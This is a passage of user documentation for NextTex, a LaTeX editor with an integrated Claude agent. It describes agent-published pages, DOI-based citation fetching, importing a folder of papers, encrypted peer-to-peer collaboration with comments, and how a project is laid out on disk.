transcript shows; the prompt's text goes to the agent ahead of it.

A prompt is a Markdown file, and its name is the file's name with hyphens
read as spaces. Put `tighten.md` in a `prompts/` folder at the project's
root and `/tighten` is one more; copy a built-in there from *What Claude
reads* and the copy is the one used, so a group can edit its own reviews
and commit them with the paper.

### It publishes a page you can send

Ask for a page and the agent publishes one: a derivation worked through, a
table for a co-author, a summary to read on your phone. It sits in the
conversation with Open and Copy link, and in the Session view's list.

A page can ask NextTex to fill things in when it is published. Its maths is
typeset by KaTeX, served by NextTex itself, with your project's own macros
and chemistry notation. A figure from your project goes in as it is, a PDF
drawn sharp at any size, so the page shows the figure your paper does. An
equation can be quoted by its label, straight from your source as it is
now, so the page never drifts from the paper.

Before you see a page, NextTex opens it in a headless Chrome, Chromium or
Edge, whichever your machine has, and tells the agent about any script
error, any maths that did not set, and what the top of the page looks
like. A page whose equations came out blank gets fixed, not handed to you.
A machine with none of those browsers says the page was not checked.

Each page has an icon for its browser tab, chosen from a set: a tracker, a
timer, an explanation, a derivation, a table and so on. A page opened from
NextTex is in NextTex's theme, dark or light; a copied link opened elsewhere
follows that reader's own system. The agent can read a
page back and change one part of it without writing it all again.

Pages stay on your machine, behind your install's sign-in, in a sandbox
that cannot reach NextTex or the network. The one thing a page can do is
keep what you do on it: a box you tick on a tracker, a note you type, is
there when you open the page again, from any browser, and for anyone
else who opens it.

### It cannot invent a citation

The agent searches Crossref, OpenAlex or Semantic Scholar and gets back real
DOIs. It adds an entry by DOI, and the BibTeX comes from the publisher's own
record rather than from the model: from Crossref, or, for a preprint or a
dataset registered elsewhere, from `doi.org`, which hands the request to
whichever agency holds the DOI. What arrives is made safe for pdflatex on
the way in, Greek letters and accents set as LaTeX and acronyms braced so a
title-casing style keeps them. It can then re-check every entry in your
bibliography against the record it claims to come from. A fabricated reference
is an academic integrity failure, so the defence is structural rather than a
matter of care: there is no path from the model's memory to your `.bib` file.

All of that is yours without an agent as well, in the References drawer. One
field takes a few words or a pasted DOI: words go to Crossref, OpenAlex
or Semantic Scholar, whichever you chose, and each result carries an
*Add* that puts the publisher's record into your `.bib` and shows the key
it made, with the full author list, the venue and the abstract on a card
when you rest on it; a DOI goes to the publisher, and the entry arrives
with its title, author and year shown, so you can check it against the
page in front of you. *Check the bibliography against its records*
re-reads the whole bibliography and lists every entry that disagrees with
the record it came from. Neither writes anything the publisher did not say.

The agent can also point. `goto` opens a file in your editor at a line,
and `show_page` turns the preview to a page of a document on the strip,
so "the table on page twelve overflows" arrives with page twelve in front
of you. Neither changes anything.

### Point it at a folder of papers

The actions button on your `.bib` file's row, *Add papers from a folder*, and NextTex walks it,
whether that is a Zotero library or a Downloads folder, finds each paper's DOI
in its own text, fetches that record from the publisher and appends it.
Nothing is added twice, and a PDF whose DOI cannot be found is reported rather
than guessed at.

The safeguard worth knowing about: a DOI printed on page one is sometimes one
the paper *cites*. So the record's title is checked against the paper's own
first pages, and a record that does not describe the paper it was found in is
refused. That check makes importing two hundred papers as trustworthy as
adding one by hand.

This works with no agent at all. **With an agent, the same papers become a
library it can search**, so it can ask what you have already read before going
to the whole literature. What it gets back is labelled as quotation rather
than instruction, because the text came out of files you downloaded.

## Writing it with somebody else

Share a project and you get an invite to send. Whoever opens it gets the
whole project, every file and what those files used to say, into a folder
of their own, and from then on the two copies stay in step. Share is on
the project's row in the list, and inside a project it is the People
drawer on the bar: who is in the project, the file each of them is in,
the invite, and Remove on a row.

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="screenshot-share-dark.png">
  <img alt="The share sheet over the projects list: two sentences saying what sharing is, the invite just made and already copied, the members with you first, Stop sharing at the left of the foot and Make an invite as the filled button." src="screenshot-share-light.png">
</picture>

*The share sheet, opened from a row. The invite is a credential; the
sentence over it says so.*

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="collab-dark.svg">
  <img alt="Two NextTex installs, each holding a whole copy, connected directly and encrypted to the other's public key, with a relay that forwards ciphertext only when a direct route cannot be made." src="collab-light.svg">
</picture>

### Both of you keep a whole copy

Yours is not a cache of somebody else's: your own files, your own version
history, your own git repository and your own backups. If the other
person's laptop is shut, or yours is, both of you carry on writing; when you
are both back, the two sets of edits are merged rather than one of them
being refused. That is true of an afternoon apart as much as of a second,
and it needs nothing switched on.

If you both rewrote the same paragraph while apart, NextTex does not stitch
the two together. It keeps both versions, one after the other, and a small
bar above them lets you keep the one you want, or both, with one click. A
paragraph only one of you touched is simply taken. The two versions sit
between `%` comment lines, so the document still builds while you decide,
and your text from before the merge is in History either way. The same
happens when a file changes on disk, from a `git pull` or another editor,
while you are typing in that paragraph.

The thing keeping in touch is the NextTex on each machine, not the browser
tab. So a collaborator's work arrives while your tab is closed, and a shared
project picks its peers back up when the server starts, so you do not have to
open it first for their afternoon's writing to land.

### You can see where they are

Their caret sits in your margin in their own colour, and says their name
for a moment whenever it moves. A strip at the end of the tabs shows who
else is in the project, filled in while they are typing, outlined while
they are only there. Their name is on the versions they wrote, so a month
later the history says who changed the paragraph.

### You can leave a note on the text

Select a word or a paragraph and choose *Comment*, or press `Ctrl-Alt-M`
(`⌘⌥M` on a Mac), and write a note on it, the way you would in the margin
of a printed draft. The text you commented on is underlined and a small
speech bubble sits beside its line number; rest the pointer on either to
read the note, and click to open the thread and reply. Everyone in the
project sees it and can answer, and a thread follows its words as the
text around it is edited, by you, by them or by another editor. When it
is settled, *Resolve* takes it off the text and into the archive at the
foot of the Comments drawer, where every thread in the project is listed
by file and a click takes you to it. A thread whose words were deleted
stays in the list and says so. Comments work in a project you have not
shared, too, as notes to yourself, and they never go into your `.tex`
files.

Claude can answer them too. Ask it to "answer the comments in
results.tex" and it reads the open threads on that file and replies in
each one, under its own name in Claude's colour, so your co-authors see
who answered. A reply is only words: it changes no text and closes no
thread, so you still decide what to do about each one.

A comment can also carry the words you would use instead: press *Suggest
a change* while writing it, and a second box holds the text you selected,
ready to edit. The other person sees the old words struck through and
yours beside them, and where the thread would say *Resolve* it says
*Accept*, which makes the change as an ordinary edit, with a version of
its own in History, and closes the thread. It is the way to say "here is
how I would put it, your call" without writing over their sentence.

### An always-on host

If your collaborators are rarely online at the same time, one install can
stay on and keep everybody's shared projects in step. It is an ordinary
NextTex with one switch on: *Settings*, *This install*, *Always-on host*.
It shows a pairing code; each writer pastes it once under *Hosts*, *Add a
host*, and from then on every project they share is kept on the host too,
so their work reaches the others through it whenever either side is
online. Nobody has to open anything on the host, and it builds no PDFs
for projects nobody opens there.

It suits a spare machine at home, a small cloud server, or a lab's shared
node: each researcher runs their own NextTex on their own machine, with
their own name and their own Claude, and the lab's node keeps the lab's
shared writing in step. There are no accounts to manage; removing an
install from the host's paired list stops it keeping anything new.

A host should start when its machine does. On Linux, the host's settings
offer *Start at boot*, which asks `loginctl` for it, or tells you the one
`sudo` command to run. On Windows, run the installer's task helper with
`-AtStartup` from an administrator's PowerShell. A Mac only starts
NextTex once somebody logs in.

### A collaborator is a public key

There are no accounts, no server in the middle, and nothing to sign up
for. Two NextTex installs find each other and talk directly, encrypted end
to end, over a connection made to the other side's key rather than to an
address. An invite is single-use and expires, and it is a credential, so
send it the way you would send a password.

### Nobody owns it, and anyone can leave

Nobody owns a shared project, which has one honest consequence worth
knowing before you rely on it: anyone in it can invite somebody, anyone can
remove anybody, and removing somebody does not take back the copy they
already have. It stops the two of you syncing. It cannot unsend a paper. The
button says so, next to itself. Somebody who is removed is told so, once,
and their copy stays theirs.

You can stop sharing from the same sheet. The others carry on without
you, and your copy stays on your computer as a project of your own, with
its history, or is deleted if you tick the box that says so. The row says
how many people it is shared with once you have. Deleting the
folder by hand is never the way out: NextTex would take that as this copy
being gone, which is what it is, and nobody else would notice anything.

### Losing your folder is not losing your place

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="lost-folder-dark.svg">
  <img alt="Your folder is deleted, moved or on a drive that went away, and your NextTex closes the project and says so. Their copy is untouched: every file, its history, its trash. Your project list offers two ways back, Find it for a folder that moved and Rejoin from collaborators for one that is gone, with no new invite." src="lost-folder-light.svg">
</picture>

If the folder on your machine is deleted, moved, or on a drive that went
away, nobody else is affected, and you are still in the share. NextTex
keeps a note of every share you are in outside the project. So the project
list can offer two ways back: find the folder, if you moved it, or rejoin
from your collaborators, with no new invite needed, into a folder that is
empty or already holds a copy of your own.

### Joining into a folder you already have

<picture>
  <source media="(prefers-color-scheme: dark)" srcset="join-copy-dark.svg">
  <img alt="The shared project on the left, your folder on the right, and between them what accepting does to each file: the same as yours, nothing; new from the others, written; only here, goes to everybody; different, the shared copy wins and yours is kept in the file's history; deleted by the others, yours goes to the trash; a git clone's own edits, merged in. Nothing is written until you accept." src="join-copy-light.svg">
</picture>

The folder an invite arrives in can already hold a copy of the files, a git
clone say. NextTex lets the shared project arrive first and then shows what
accepting would do to each file: the same as yours, new from the others,
only here, or different. Where a file differs the shared copy wins, and
whatever it replaces goes to that file's history or to the trash rather
than anywhere it cannot be got back from. A git clone's own uncommitted
edits are merged in where git can merge them cleanly. Nothing is written
until you accept.

### Git and the agent stay yours

Each of you keeps your own `.git`, so committing and pushing are yours
alone. Pull between sessions rather than during one, because a pull
replaces a whole file and will win against a collaborator's untouched
paragraphs. And your conversation with the agent is yours: the writing is
shared, the chat is not.

## What it is not

**Collaborative between installs, not in a browser.** Everyone who works on a
shared project runs their own NextTex and holds the whole thing: the files,
their history, their own git repository. There are no accounts and no guest
links, and a collaborator is a public key, so there is nobody to sign up with
and nothing in the middle to go down. Comments, and suggested words a
co-author accepts with one press, are described above. What there is not:
tracked changes, or any notion of who is allowed to do what.
Everybody in a shared project can do everything, including inviting somebody
else, disconnecting somebody else, and leaving.

**Not a git client**, and not a general-purpose editor.

**Sharing needs a platform iroh builds for**: Linux, Windows, and Macs with
Apple silicon. There is no build for an Intel Mac, so on one of those the
share sheet says sharing is unavailable and everything else works exactly as
it does anywhere. The installer treats iroh as optional for the same reason:
a missing build costs you the one feature, not the install.

What has and has not been verified on Windows is in
[install.md](install.md#windows).

## A project on disk

Point NextTex at any folder containing a LaTeX document: *Open a folder*,
under *Other ways in* on the projects screen, takes a path typed in or
picked with Browse, which walks the disk of the machine NextTex is running
on. `examples/minimal-article` is there to try it on. A new project starts from a template, chosen under *Start from* with
*Change*, which lists them all with a field to search them. Six are for
every day: an article, a report in chapters, a talk, a letter, a job
application, which is a resume and a cover letter as two documents with a
`posting.md` beside them for the listing's notes, the shape a folder per
application takes, and a reply to reviewers. Twelve are for a venue: ACM,
IEEE conference and journal, Springer LNCS, Elsevier and Elsevier CAS,
AMS, REVTeX, Oxford, a thesis, a CV and a metropolis talk, each on the
publisher's own class from TeX Live, which NextTex installs when your TeX
lacks it. The yearly conference kits, NeurIPS, ICML, ICLR, ACL, CVPR and
AAAI, and a few publishers' journal templates cannot be passed on, so the
list says how to get each from its publisher and links to the page. A
project that exists somewhere else is brought here from the "Other ways in"
menu: choose a zip somebody sent, type an arXiv id, or paste a git
URL, and it arrives in a new folder. A zip's entries that would run or
leave the folder, a `Makefile`, a `.claude/`, a `../`, are left out and
named; a clone keeps its `.git`. A project can carry a `nexttex.toml`:

```toml
[project]
name = "My Thesis"
build_dir = "build"

# Written by the settings sheet and yours to edit. Per project rather than
# per browser: a forty-file thesis takes twenty seconds to build and a
# one-page note takes one.
autocompile = true      # build as you type; ⌘S builds when this is off
mark_errors = true      # mark compile errors in the text itself
mark_warnings = false   # and chktex warnings, which are noisier
engine = "xelatex"      # or "lualatex"; pdflatex when the line is absent
shell_escape = true     # asks for -shell-escape; each computer still says yes once
page_limit = 8          # the venue's limit, for Before you submit; absent means none
blind = true            # an author, an affiliation or an acknowledgement is a finding

# Warnings a document's builds leave out, written by "Hide warnings like
# this" on an opened warning in the Build drawer. A number in one stands
# for any number, and errors are never hidden.
[project.hide_warnings]
"chapter1-standalone.tex" = ["Suppressing link with empty target"]
```

There is no main file to name. Every `.tex` with a `\documentclass` and a
`\begin{document}` of its own that no other file reads is a document with
its own PDF, the way a folder of notebooks is a folder of notebooks. The
preview shows whichever one you are writing: open a chapter and the page is
the document that includes it. A document in a subfolder is built from
that folder, the way `pdflatex paper.tex` run there would build it, so
its `\input`, `\graphicspath` and a style file beside it resolve against
the folder. The project root stays on the search path, so a path written
from the root still resolves too. Every document's PDF and log land in
the one `build_dir`, named after the file, which is why two documents
cannot share a stem. Which documents are on the preview strip is
remembered in `.nexttex/`, not here, because it is yours rather than the
project's.

A project is registered, not imported, so NextTex never deletes a folder.
A row's **Archive** puts a project that is finished, a thesis submitted or
an application sent, out of the way and keeps it; **Trash** puts one on
the way out. **Archived** and **Trash**, two quiet links beside the
Projects heading, open their views, always there whether or not anything
is in them, where **Restore** brings a project back, opening one makes it
active again, and **Delete** in the trash, or **Empty the trash**, forgets
the entry and leaves the files exactly where they are.

A row's **Duplicate** copies a project's folder beside it, as "Thesis
copy", and opens the copy: the way to start the next job application from
the last. The copy is your writing and settings; the build, the version
history, the comments and `.git` stay with the original.

Renaming or moving a chapter or a figure in the Files drawer asks, once,
under the row, whether to change the `\input`, `\include`,
`\includegraphics` or bibliography lines that name it, and changes them the
way F2 renames a label, with a version for each file. Anything typed after
`\end{document}` is drawn in grey, since TeX never reads it, with a line
under `\end{document}` saying so.

Everything NextTex adds lives in one directory beside your files, and none of
it is needed to compile:

```
your-paper/
├── main.tex                 your files, untouched
├── chapters/
├── references.bib
├── prompts/                 your own /commands for the agent, if you keep any
├── build/                   latexmk's output
└── .nexttex/                everything NextTex adds
    ├── history/             versions, content-addressed
    ├── trash/               deleted files, kept until you say otherwise
    ├── transcript.jsonl     the conversation
    ├── context/             what you gave the agent to read
    └── collab/              the shared documents, if you have shared it
```

Delete `.nexttex/` and you have exactly the LaTeX project you started with.
On a shared project, leave from the share sheet first: deleting the folder's
records by hand tells nobody, so the others would still count you as a
member and keep trying to reach you.

## Documents for maintainers

- [architecture.md](architecture.md): how it works inside. What the
  parts are, what each one owns, and why the awkward decisions are the way
  they are.
- [design.md](design.md): the specification the interface was built
  against, the audits it was reviewed in, and every decision with its reason.
- [style-guide.md](style-guide.md): the look, written down as rules
  for anything added to the interface later: the tokens, the type roles, the
  kit, how things behave, and what every change ships with.
- [project-context.md](project-context.md): how a template, a
  handbook and a sample of your own writing change what the agent produces.
- [testing.md](testing.md): the four test tiers, why each exists,
  and the bugs they found.
- [bug-reports.md](bug-reports.md): what a bug report carries, and
  how one becomes a fix on `master` and a comment saying how to take it.
- [TRACKER.md](../TRACKER.md): what is being worked on and what is waiting,
  each waiting item with its reason. Working state rather than
  documentation, which is why it sits outside `docs/`, and it is struck and
  added to in the same commit as the code so it cannot drift out of date on
  its own.
- [ROADMAP.md](../ROADMAP.md): what will be built next, in the order it
  should be built, with a reason on every item and on everything left out.
  Working state like the tracker, which is why it is beside it rather than
  under `docs/`; an item leaves it when the tracker takes it up.
